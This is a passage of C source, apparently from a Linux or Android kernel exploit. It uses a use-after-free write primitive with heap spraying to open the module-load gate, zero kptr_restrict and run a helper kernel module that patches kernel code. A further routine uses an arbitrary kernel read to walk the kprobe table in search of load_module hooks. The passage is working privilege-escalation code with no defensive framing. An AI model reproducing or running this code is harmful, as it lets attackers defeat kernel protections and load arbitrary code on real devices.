                (void)write_store_retry(idx_addr + 6, 1, spray, "gate.idx1");
                (void)write_store_retry(strtab_addr, 0, spray, "gate.str0");
            }
        }

        int pe = gate_module_probe_errno();
        wlog("[gate] init_module probe round=%d errno=%d (%s)\n", round, pe, strerror(pe));
        if (pe != EPERM) gate_open = 1;
    }

    if (!gate_open) {
        wlog("[gate] module-load gate still closed (init_module returns EPERM); refusing module load\n");
        goto done;
    }

    /* With module-load gate open, pin kptr_restrict=0 and neutralise its restore
     * stores via vrhd.ko when staged (non-fatal if unavailable: ko_bound.ko is
     * pre-bound offline and does not rely on /proc/kallsyms). */
    (void)write_store_retry(g_p.sym_kptr_restrict + slide, 1, spray, "gate.kptr");
    long kp_now = rd_num("/proc/sys/kernel/kptr_restrict");
    wlog("[gate] kptr_restrict after UAF zero=%ld\n", kp_now);

    if (work_dir != NULL) {
        int hrc = run_vrhd_helper(slide, work_dir, base, core_size);
        wlog("[gate] vrhd helper result=%d (0=patched)\n", hrc);
        /* Re-verify module-load gate still open after loading helper. */
        int pe = gate_module_probe_errno();
        wlog("[gate] post-vrhd init_module probe errno=%d (%s)\n", pe, strerror(pe));
        if (pe == EPERM) gate_open = 0;
    }

    if (gate_open && work_dir != NULL) {
        char ksha[512];
        snprintf(ksha, sizeof(ksha), "%s/ko.sha.bin", work_dir);
        feed_bsp_hash_file(ksha);
        rc = 0;
    }
done:
    gate_cleanup_kprobe();
    return rc;
}

/* Diagnostic: walk kprobe_table via the vr_rd kprobe read channel and print
 * addr / pre_handler / symbol_name of every registered kprobe. */
int gate_debug_kprobes(unsigned long long slide, int spray)
{
    unsigned long long lm = g_p.sym_load_module + slide;
    unsigned long long kt = g_p.sym_kprobe_table + slide;
    unsigned long long hv[64], heads[64], queue[2048], seen[500];
    unsigned char hg[64];
    int qh = 0, qt = 0, ns = 0;

    (void)spray;
    wlog("[kpscan] lm=%#llx kt=%#llx\n", lm, kt);
    if (probe_begin() != 0) {
        wlog("[kpscan] probe_begin failed\n");
        return -1;
    }
    for (int i = 0; i < 64; i++) heads[i] = kt + (unsigned long long)i * 8ULL;
    int kr = kread_qwords(heads, 64, hv, hg);
    int nheads = 0;
    for (int i = 0; i < 64; i++) {
        if (hg[i]) {
            nheads++;
            if (canonical_ptr(hv[i]) && qt < 2048) queue[qt++] = hv[i];
        }
    }
    wlog("[kpscan] heads: rc=%d nonempty=%d queued=%d\n", kr, nheads, qt);
    while (qh < qt && ns < 500) {
        unsigned long long cur = queue[qh++];
        unsigned long long fv[8];
        unsigned char fg[8];
        unsigned long long fa[8];
        int dup = 0;

        for (int s = 0; s < ns; s++) if (seen[s] == cur) { dup = 1; break; }
        if (dup) continue;
        seen[ns++] = cur;
        if (!canonical_ptr(cur)) continue;
        fa[0] = cur + g_p.kp_addr_off;
        fa[1] = cur + g_p.kp_pre_off;
        fa[2] = cur + g_p.kp_hlist_off;
        fa[3] = cur + g_p.kp_list_off;
        fa[4] = cur + 0x30; /* symbol_name */
        fa[5] = cur + 0x38; /* offset */
        fa[6] = cur + 0x48; /* post_handler */
        fa[7] = cur + 0x50; /* opcode */
        if (kread_qwords(fa, 8, fv, fg) != 0) continue;
        if (fg[2] && canonical_ptr(fv[2]) && qt < 2048) queue[qt++] = fv[2] - g_p.kp_hlist_off;
        if (fg[3] && canonical_ptr(fv[3]) && qt < 2048) queue[qt++] = fv[3] - g_p.kp_list_off;
        if (ns <= 60 || (fg[0] && fv[0] == lm)) {
            char sname[64] = "";
            if (fg[4] && canonical_ptr(fv[4]) && read_bytes(fv[4], (unsigned char *)sname, 48) == 0) {
                sname[47] = 0;
            }
            wlog("[kpscan] #%d kp=%#llx addr=%#llx pre=%#llx sym='%s'%s\n",
                 ns, cur, fg[0] ? fv[0] : 0ULL, fg[1] ? fv[1] : 0ULL, sname,
                 (fg[0] && fv[0] == lm) ? "  <== LOAD_MODULE" : "");
        }
    }
    wlog("[kpscan] walked=%d remaining_queue=%d\n", ns, qt - qh);
    gate_cleanup_kprobe();
    return 0;
}
